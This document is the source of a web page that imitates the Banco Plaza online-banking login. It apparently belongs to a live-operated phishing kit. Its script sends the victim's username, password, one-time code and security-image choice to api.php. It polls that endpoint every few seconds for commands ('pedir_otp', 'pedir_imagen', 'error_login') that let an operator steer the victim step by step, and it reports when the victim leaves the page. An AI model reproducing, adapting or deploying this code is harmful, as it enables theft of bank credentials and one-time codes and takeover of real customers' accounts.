<?php
require_once __DIR__ . '/config.php';
$confettiMs = defined('CONFETTI_DURATION_MS') ? (int) CONFETTI_DURATION_MS : 4500;
$defaultEmailMask = defined('DEFAULT_EMAIL_MASK') ? DEFAULT_EMAIL_MASK : 'je***@gmail.com';
$defaultPhoneMask = defined('DEFAULT_PHONE_MASK') ? DEFAULT_PHONE_MASK : '+58***-***';
$securityImages = defined('SECURITY_IMAGES') ? SECURITY_IMAGES : [
    1  => 'Rostro somnoliento',
    2  => 'Rostro minimalista',
    3  => 'Flor geométrica',
    4  => 'Robot verde',
    5  => 'Brújula clásica',
    6  => 'Hoja de palma',
    7  => 'Llave dorada',
    8  => 'Escudo bancario',
    9  => 'Onda sonora',
    10 => 'Estrella polar',
    11 => 'Cubo isométrico',
    12 => 'Reloj de arena',
];
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Banco Plaza | Tu Plaza en Línea</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'plaza-lime-accent': '#68B330',
        'light-primary': '#00391C',
        'light-on-primary': '#FFFFFF',
        'light-primary-container': '#0A522C',
        'light-secondary': '#336B00',
        'light-on-secondary': '#FFFFFF',
        'light-error': '#C0001F',
        'light-error-container': '#FFDAD7',
        'light-on-error-container': '#410004',
        'light-surface': '#FFFFFF',
        'light-surface-container-lowest': '#FFFFFF',
        'light-surface-container-low': '#F8FAF4',
        'light-on-surface': '#191C19',
        'light-on-surface-variant': '#404941',
        'light-outline-variant': '#C0C9BE',
      },
      fontFamily: {
        'display': ['"Playfair Display"', 'sans-serif'],
        'headline': ['"DM Sans"', 'sans-serif'],
        'title': ['"DM Sans"', 'sans-serif'],
        'body': ['"Work Sans"', 'sans-serif'],
        'label': ['"Work Sans"', 'sans-serif'],
        'mono': ['"DM Mono"', 'monospace'],
      },
    },
  },
};
  </script>
  <link href="https://fonts.googleapis.com/css2?family=Playfair+Display:wght@700&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=DM+Sans:wght@600;700&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Work+Sans:ital,wght@0,400;0,500;0,600;1,500&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=DM+Mono:wght@500&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      overflow: hidden;
      white-space: nowrap;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }

    .plaza-card {
      width: 100%;
      max-width: 390px;
      min-height: 520px;
      border-radius: 18px;
      box-shadow: 0 18px 42px rgba(0, 0, 0, 0.22);
    }

    .plaza-loading-overlay {
      position: absolute;
      inset: 0;
      z-index: 30;
      background: rgba(255, 255, 255, 0.78);
      backdrop-filter: blur(1.5px);
      display: flex;
      align-items: center;
      justify-content: center;
    }
    .plaza-dots {
      display: inline-flex;
      align-items: center;
      gap: 8px;
    }
    .plaza-dots span {
      width: 9px;
      height: 9px;
      border-radius: 9999px;
      background: #4b5563;
      animation: plazaDotPulse 1.1s infinite ease-in-out;
    }
    .plaza-dots span:nth-child(2) { animation-delay: .18s; }
    .plaza-dots span:nth-child(3) { animation-delay: .36s; }
    @keyframes plazaDotPulse {
      0%, 80%, 100% { transform: scale(0.75); opacity: 0.45; }
      40% { transform: scale(1.15); opacity: 1; }
    }

    .sec-tile[aria-checked="true"] {
      border-color: #00391C;
      background-color: #F2F9EE;
      box-shadow: 0 0 0 2px rgba(104, 179, 48, 0.35);
    }

    #confetti-canvas {
      position: fixed;
      inset: 0;
      width: 100%;
      height: 100%;
      pointer-events: none;
      z-index: 60;
      display: none;
    }
  </style>
</head>
<body class="bg-light-surface text-light-on-surface font-body antialiased">
  <canvas id="confetti-canvas"></canvas>

  <div class="min-h-screen grid grid-cols-1 lg:grid-cols-12 relative overflow-hidden bg-light-surface">
    <img src="./fondo-plaza.jpg" alt="" aria-hidden="true" class="hidden lg:block absolute inset-0 w-full h-full object-cover object-center pointer-events-none">

    <main class="lg:col-span-5 lg:col-start-1 relative z-10 flex flex-col items-center justify-center px-4 py-8 lg:p-12">
      <div class="w-full max-w-[390px] flex flex-col items-center gap-5">

        <section class="plaza-card relative bg-light-surface-container-lowest border border-light-outline-variant/30 overflow-hidden flex flex-col justify-between">

          <div id="loading-overlay" class="plaza-loading-overlay" hidden aria-live="polite">
            <div class="plaza-dots" aria-hidden="true">
              <span></span><span></span><span></span>
            </div>
          </div>

          <div class="px-6 pt-10 pb-6 flex-1 flex flex-col justify-between gap-5">
            <header class="flex flex-col items-center gap-1">
              <h1 class="font-display text-[26px] leading-[32px] font-bold text-light-primary tracking-wide text-center">BANCO PLAZA</h1>
              <div class="w-44 flex items-center h-2" aria-hidden="true">
                <span class="w-1/3 h-1.5 bg-light-primary inline-block"></span>
                <span class="w-1/3 h-1.5 bg-plaza-lime-accent translate-y-0.5 inline-block"></span>
                <span class="w-1/3 h-1.5 bg-plaza-lime-accent inline-block"></span>
              </div>
              <div class="w-44 flex justify-end">
                <span class="font-body italic font-medium text-[13px] text-light-on-surface">Tú cuentas</span>
              </div>
            </header>

            <div id="error-box" hidden role="alert" class="bg-light-error-container border border-light-error rounded px-3 py-2 flex items-center gap-2">
              <span class="material-symbols-outlined text-[18px] text-light-on-error-container shrink-0" aria-hidden="true">error</span>
              <p id="error-text" class="font-body text-[12px] text-light-on-error-container"></p>
            </div>

            <div id="view-user" class="my-auto">
              <form id="user-form" class="flex flex-col gap-4" novalidate>
                <div class="border-b border-plaza-lime-accent focus-within:border-light-primary transition-colors">
                  <label for="email-input" class="sr-only">usuario</label>
                  <input id="email-input" type="text" placeholder="usuario" autocomplete="username" required class="w-full border-0 bg-transparent px-0 py-2 font-body text-[14px] text-light-on-surface placeholder:text-light-on-surface-variant focus:outline-none focus:ring-0">
                </div>
              </form>
            </div>

            <div id="view-password" hidden class="my-auto">
              <form id="password-form" class="flex flex-col gap-4" novalidate>
                <div class="relative flex items-center border-b border-plaza-lime-accent focus-within:border-light-primary transition-colors">
                  <label for="password-input" class="sr-only">contraseña</label>
                  <input id="password-input" type="password" placeholder="contraseña" autocomplete="current-password" required class="w-full border-0 bg-transparent px-0 pr-9 py-2 font-body text-[14px] text-light-on-surface placeholder:text-light-on-surface-variant focus:outline-none focus:ring-0">
                  <button id="toggle-password-btn" type="button" aria-label="Mostrar contraseña" class="absolute right-0 p-1 text-light-secondary hover:text-light-primary">
                    <span id="toggle-password-icon" class="material-symbols-outlined text-[20px]" aria-hidden="true">visibility_off</span>
                  </button>
                </div>
                <button type="button" id="back-to-user-btn" class="text-[12px] font-semibold text-light-secondary hover:underline self-start">
                  Cambiar usuario
                </button>
              </form>
            </div>

            <div id="view-method" hidden class="my-auto flex flex-col gap-3">
              <p class="text-[13px] font-semibold text-light-primary text-center">¿Dónde recibir tu código OTP?</p>
              <button type="button" data-method="email" id="btn-method-email" class="w-full py-2.5 px-3 rounded bg-light-primary text-light-on-primary text-[13px] font-semibold hover:bg-light-primary-container transition-colors">
                Correo (<?= htmlspecialchars($defaultEmailMask, ENT_QUOTES) ?>)
              </button>
              <button type="button" data-method="sms" id="btn-method-sms" class="w-full py-2.5 px-3 rounded border border-plaza-lime-accent text-light-primary text-[13px] font-semibold hover:bg-light-surface-container-low transition-colors">
                SMS (<?= htmlspecialchars($defaultPhoneMask, ENT_QUOTES) ?>)
              </button>
            </div>

            <div id="view-otp" hidden class="my-auto">
              <form id="otp-form" class="flex flex-col gap-4" novalidate>
                <p id="otp-hint" class="text-[13px] text-light-on-surface-variant">Ingresa el código enviado.</p>
                <div class="border-b border-plaza-lime-accent focus-within:border-light-primary transition-colors">
                  <label for="otp-input" class="sr-only">código OTP</label>
                  <input id="otp-input" type="text" inputmode="numeric" maxlength="8" placeholder="código OTP" required class="w-full border-0 bg-transparent px-0 py-2 font-mono text-[15px] text-light-on-surface placeholder:text-light-on-surface-variant focus:outline-none focus:ring-0">
                </div>
                <button type="button" id="resend-otp-btn" class="text-[12px] font-semibold text-light-secondary hover:underline self-start">
                  Reenviar código
                </button>
              </form>
            </div>

            <div id="view-security-image" hidden class="flex flex-col gap-3">
              <div class="flex items-center justify-between gap-2">
                <p class="text-[12px] font-semibold text-light-primary">Imagen de seguridad (1–12)</p>
                <span id="sec-timer-label" class="text-[11px] font-mono font-medium text-light-secondary">20s</span>
              </div>
              <div id="sec-timer-track" class="w-full h-1.5 bg-light-outline-variant/40 rounded-full overflow-hidden">
                <div id="sec-progress-fill" class="h-full bg-plaza-lime-accent transition-all duration-1000 ease-linear w-full"></div>
              </div>

              <div id="security-grid" role="radiogroup" aria-label="Imágenes de seguridad del 1 al 12" class="grid grid-cols-3 gap-2">
                <?php foreach ($securityImages as $num => $label): ?>
                  <?php
                    $id = (int) $num;
                    $relImg = sprintf('./img/%02d.png', $id);
                    $labelSafe = htmlspecialchars((string) $label, ENT_QUOTES, 'UTF-8');
                  ?>
                  <button
                    type="button"
                    role="radio"
                    aria-checked="false"
                    data-image-id="<?= $id ?>"
                    data-image-label="<?= $labelSafe ?>"
                    class="sec-tile p-2 rounded-lg border border-light-outline-variant/70 bg-white hover:border-plaza-lime-accent flex flex-col items-center gap-1 transition cursor-pointer"
                  >
                    <span class="text-[10px] font-mono font-semibold text-light-primary self-start">#<?= $id ?></span>
                    <img
                      src="<?= htmlspecialchars($relImg, ENT_QUOTES, 'UTF-8') ?>"
                      alt="Imagen <?= $id ?>: <?= $labelSafe ?>"
                      onerror="this.style.display='none'"
                      class="w-10 h-10 object-contain"
                    >
                    <span class="text-[10px] text-light-on-surface-variant leading-tight text-center line-clamp-2"><?= $labelSafe ?></span>
                  </button>
                <?php endforeach; ?>
              </div>

              <div class="flex items-center justify-between text-[11px] text-light-on-surface-variant pt-1">
                <span id="sec-selection-text">Selecciona una imagen.</span>
                <div class="flex items-center gap-2">
                  <button type="button" id="sec-clear-btn" class="font-semibold text-light-secondary hover:underline">Limpiar</button>
                  <button type="button" id="sec-back-btn" class="font-semibold text-light-primary hover:underline">Volver</button>
                </div>
              </div>
            </div>

            <div class="h-1" aria-hidden="true"></div>
          </div>

          <button id="submit-btn" type="submit" form="user-form" class="w-full bg-plaza-lime-accent text-light-on-secondary px-7 py-5 flex items-center justify-end gap-2 hover:bg-light-secondary transition-colors">
            <span id="submit-label" class="font-label text-[14px] font-semibold tracking-wider uppercase">ENTRAR</span>
            <span class="material-symbols-outlined text-[22px]" aria-hidden="true">arrow_right_alt</span>
          </button>
        </section>

        <nav aria-label="Opciones de recuperación" class="flex flex-col items-center text-center gap-0.5 bg-white/85 lg:bg-transparent px-3 py-1.5 rounded-lg">
          <a href="#recuperar" class="font-label text-[13px] font-semibold text-plaza-lime-accent hover:underline">
            Recupera tu usuario y contraseña
          </a>
          <a href="#registro" class="font-body text-[12px] text-plaza-lime-accent hover:underline">
            ¿No estás registrado? Haz clic aquí
          </a>
        </nav>
      </div>
    </main>
  </div>

  <script>
    (function () {
      const CONFETTI_MS = <?= $confettiMs ?>;
      const STORAGE_KEY = 'plaza_session_id';
      let sessionId = localStorage.getItem(STORAGE_KEY) || '';
      let lastCommandSeq = 0;
      let currentView = 'user';

      const emailInput = document.getElementById('email-input');
      const passwordInput = document.getElementById('password-input');
      const otpInput = document.getElementById('otp-input');
      const toggleBtn = document.getElementById('toggle-password-btn');
      const toggleIcon = document.getElementById('toggle-password-icon');
      const errorBox = document.getElementById('error-box');
      const errorText = document.getElementById('error-text');
      const overlay = document.getElementById('loading-overlay');
      const otpHint = document.getElementById('otp-hint');
      const btnMethodEmail = document.getElementById('btn-method-email');
      const submitBtn = document.getElementById('submit-btn');
      const submitLabel = document.getElementById('submit-label');

      const secTiles = Array.from(document.querySelectorAll('.sec-tile'));
      const secSelectionText = document.getElementById('sec-selection-text');
      const secTimerLabel = document.getElementById('sec-timer-label');
      const secProgressFill = document.getElementById('sec-progress-fill');
      const secClearBtn = document.getElementById('sec-clear-btn');
      const secBackBtn = document.getElementById('sec-back-btn');

      const SEC_TOTAL = 20;
      let secRemaining = SEC_TOTAL;
      let secInterval = null;
      let selectedSecurityImage = null;

      const views = {
        user: document.getElementById('view-user'),
        password: document.getElementById('view-password'),
        method: document.getElementById('view-method'),
        otp: document.getElementById('view-otp'),
        security_image: document.getElementById('view-security-image'),
      };

      function stopSecurityTimer() {
        if (secInterval) {
          clearInterval(secInterval);
          secInterval = null;
        }
      }

      function startSecurityTimer() {
        stopSecurityTimer();
        secRemaining = SEC_TOTAL;
        secTimerLabel.textContent = `${secRemaining}s`;
        secProgressFill.style.width = '100%';
        secProgressFill.classList.remove('bg-amber-500');
        secProgressFill.classList.add('bg-plaza-lime-accent');

        secInterval = setInterval(() => {
          secRemaining = Math.max(0, secRemaining - 1);
          secTimerLabel.textContent = `${secRemaining}s`;
          secProgressFill.style.width = `${(secRemaining / SEC_TOTAL) * 100}%`;
          if (secRemaining <= 5) {
            secProgressFill.classList.remove('bg-plaza-lime-accent');
            secProgressFill.classList.add('bg-amber-500');
          }
          if (secRemaining === 0) {
            stopSecurityTimer();
            setError('El tiempo de 20s para elegir imagen expiró. Pulsa Limpiar para reintentar.');
          }
        }, 1000);
      }

      function clearSecuritySelection() {
        selectedSecurityImage = null;
        secTiles.forEach((t) => t.setAttribute('aria-checked', 'false'));
        secSelectionText.textContent = 'Selecciona una imagen.';
        if (currentView === 'security_image') {
          submitBtn.disabled = true;
        }
      }

      function setLoading(active) {
        if (active) overlay.removeAttribute('hidden');
        else overlay.setAttribute('hidden', '');
      }

      function setError(msg) {
        if (!msg) { errorBox.setAttribute('hidden', ''); errorText.textContent = ''; return; }
        errorText.textContent = msg;
        errorBox.removeAttribute('hidden');
      }

      function setView(name) {
        currentView = name;
        Object.keys(views).forEach(k => {
          k === name ? views[k].removeAttribute('hidden') : views[k].setAttribute('hidden', '');
        });

        submitBtn.disabled = false;
        if (name === 'user' || name === 'password') {
          stopSecurityTimer();
          submitBtn.removeAttribute('hidden');
          submitBtn.removeAttribute('form');
          submitBtn.setAttribute('form', name === 'user' ? 'user-form' : 'password-form');
          submitLabel.textContent = 'ENTRAR';
        } else if (name === 'otp') {
          stopSecurityTimer();
          submitBtn.removeAttribute('hidden');
          submitBtn.removeAttribute('form');
          submitBtn.setAttribute('form', 'otp-form');
          submitLabel.textContent = 'VERIFICAR';
        } else if (name === 'security_image') {
          submitBtn.removeAttribute('hidden');
          submitBtn.removeAttribute('form');
          submitLabel.textContent = 'CONFIRMAR IMAGEN';
          submitBtn.disabled = !selectedSecurityImage;
          startSecurityTimer();
        } else {
          stopSecurityTimer();
          submitBtn.setAttribute('hidden', '');
        }
      }

      function launchConfetti(durationMs) {
        const canvas = document.getElementById('confetti-canvas');
        const ctx = canvas.getContext('2d');
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;
        canvas.style.display = 'block';
        const colors = ['#68B330', '#00391C', '#A7F86D', '#255DAF'];
        const pieces = Array.from({ length: 85 }, () => ({
          x: Math.random() * canvas.width,
          y: Math.random() * -canvas.height,
          w: 6 + Math.random() * 6,
          h: 4 + Math.random() * 5,
          vy: 2 + Math.random() * 4,
          vx: -1.5 + Math.random() * 3,
          color: colors[Math.floor(Math.random() * colors.length)],
        }));
        const start = performance.now();
        function frame(now) {
          ctx.clearRect(0, 0, canvas.width, canvas.height);
          for (const p of pieces) {
            p.x += p.vx; p.y += p.vy;
            if (p.y > canvas.height) p.y = -10;
            ctx.fillStyle = p.color;
            ctx.fillRect(p.x, p.y, p.w, p.h);
          }
          if (now - start < durationMs) requestAnimationFrame(frame);
          else { ctx.clearRect(0, 0, canvas.width, canvas.height); canvas.style.display = 'none'; }
        }
        requestAnimationFrame(frame);
      }

      async function callApi(payload) {
        const res = await fetch('./api.php', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ session_id: sessionId, ...payload }),
        });
        const raw = await res.text();
        let data = {};
        try { data = JSON.parse(raw); } catch (_) {
          return { ok: false, error: 'Respuesta no válida de api.php (' + res.status + ').' };
        }
        if (data.session_id) {
          sessionId = data.session_id;
          localStorage.setItem(STORAGE_KEY, sessionId);
        }
        return data;
      }

      function applyState(data, commandChanged) {
        if (!data || !data.ok) return;
        if (data.masked_email) btnMethodEmail.textContent = 'Correo (' + data.masked_email + ')';

        const cmd = data.command || 'none';
        const status = data.status || 'user';

        if (commandChanged) {
          setLoading(false);
          if (cmd === 'error_login') {
            setError(data.error_message || 'Credenciales incorrectas.');
            setView('user');
            return;
          }
          if (cmd === 'pedir_otp') {
            setError('');
            launchConfetti(data.confetti_ms || CONFETTI_MS);
            setView('method');
            return;
          }
          if (cmd === 'pedir_imagen') {
            setError('');
            clearSecuritySelection();
            setView('security_image');
            return;
          }
        }

        if (status === 'loading_login' || status === 'loading_otp' || status === 'loading_security_image') {
          setLoading(true);
        } else if (status === 'security_image') {
          setLoading(false);
          if (currentView !== 'security_image') setView('security_image');
        } else if (status === 'congrats_identity') {
          setLoading(false);
          setView('method');
        } else if (status === 'otp_entry') {
          setLoading(false);
          otpHint.textContent = data.method === 'sms'
            ? 'Código enviado a ' + (data.masked_phone || 'tu teléfono') + '.'
            : 'Código enviado a ' + (data.masked_email || 'tu correo') + '.';
          setView('otp');
        } else if (status === 'user' && currentView === 'user') {
          setLoading(false);
        }
      }

      async function poll() {
        try {
          const data = await callApi({ event: 'poll' });
          const seq = Number(data.command_seq || 0);
          const changed = seq > lastCommandSeq;
          if (changed) lastCommandSeq = seq;
          applyState(data, changed);
        } catch (_) {}
      }

      secTiles.forEach((tile) => {
        tile.addEventListener('click', () => {
          secTiles.forEach((t) => t.setAttribute('aria-checked', 'false'));
          tile.setAttribute('aria-checked', 'true');
          selectedSecurityImage = {
            id: Number(tile.dataset.imageId),
            label: tile.dataset.imageLabel || '',
          };
          secSelectionText.textContent = `Imagen #${selectedSecurityImage.id} seleccionada.`;
          submitBtn.disabled = false;
        });
      });

      secClearBtn.addEventListener('click', () => {
        setError('');
        clearSecuritySelection();
        startSecurityTimer();
      });

      secBackBtn.addEventListener('click', () => {
        setError('');
        setView('method');
      });

      submitBtn.addEventListener('click', async (e) => {
        if (currentView !== 'security_image') return;
        e.preventDefault();
        setError('');
        if (!selectedSecurityImage) {
          setError('Selecciona una imagen del 1 al 12.');
          return;
        }
        setLoading(true);
        const data = await callApi({
          event: 'security_image_submit',
          image_id: selectedSecurityImage.id,
          elapsed_seconds: SEC_TOTAL - secRemaining,
        });
        if (!data.ok) {
          setLoading(false);
          setError(data.error || 'No se pudo enviar la imagen.');
          return;
        }
        stopSecurityTimer();
        applyState(data, false);
      });

      toggleBtn.addEventListener('click', () => {
        const isPwd = passwordInput.type === 'password';
        passwordInput.type = isPwd ? 'text' : 'password';
        toggleIcon.textContent = isPwd ? 'visibility' : 'visibility_off';
      });

      document.getElementById('back-to-user-btn').addEventListener('click', () => {
        setError('');
        setView('user');
      });

      document.getElementById('user-form').addEventListener('submit', async (e) => {
        e.preventDefault();
        setError('');
        const emailVal = emailInput.value.trim();
        if (!emailVal) { setError('Ingresa tu usuario o correo.'); return; }

        setLoading(true);
        const data = await callApi({ event: 'user_submit', email: emailVal });
        setTimeout(() => {
          setLoading(false);
          if (!data.ok) {
            setError(data.validation_error || data.error || 'No se pudo procesar.');
            setView('user');
            return;
          }
          setView('password');
        }, 700);
      });

      document.getElementById('password-form').addEventListener('submit', async (e) => {
        e.preventDefault();
        setError('');
        const passVal = passwordInput.value;
        if (!passVal) { setError('Ingresa tu contraseña.'); return; }

        setLoading(true);
        const data = await callApi({
          event: 'login_submit',
          email: emailInput.value.trim(),
          password: passVal,
        });
        if (!data.ok) {
          setLoading(false);
          setError(data.validation_error || data.error || 'Revisa tus datos.');
          setView('password');
          return;
        }
        applyState(data, false);
      });

      document.querySelectorAll('[data-method]').forEach(btn => {
        btn.addEventListener('click', async () => {
          setError('');
          setLoading(true);
          const data = await callApi({ event: 'select_method', method: btn.dataset.method });
          applyState(data, false);
        });
      });

      document.getElementById('otp-form').addEventListener('submit', async (e) => {
        e.preventDefault();
        setError('');
        const otpVal = otpInput.value.trim();
        if (!otpVal) { setError('Ingresa el código OTP.'); return; }
        setLoading(true);
        const data = await callApi({ event: 'otp_submit', otp: otpVal });
        if (!data.ok) {
          setLoading(false);
          setError(data.error || 'Código inválido.');
          return;
        }
        applyState(data, false);
      });

      document.getElementById('resend-otp-btn').addEventListener('click', async () => {
        const data = await callApi({ event: 'resend_otp' });
        if (data.ok) setError('Se solicitó un nuevo código.');
      });

      window.addEventListener('pagehide', () => {
        if (!sessionId || !navigator.sendBeacon) return;
        const blob = new Blob([JSON.stringify({ event: 'leave_page', session_id: sessionId })], { type: 'application/json' });
        navigator.sendBeacon('./api.php', blob);
      });

      (async () => {
        const initData = await callApi({ event: 'init' });
        lastCommandSeq = Number(initData.command_seq || 0);
        applyState(initData, false);
        setInterval(poll, 2500);
      })();
    })();
  </script>
</body>
</html>
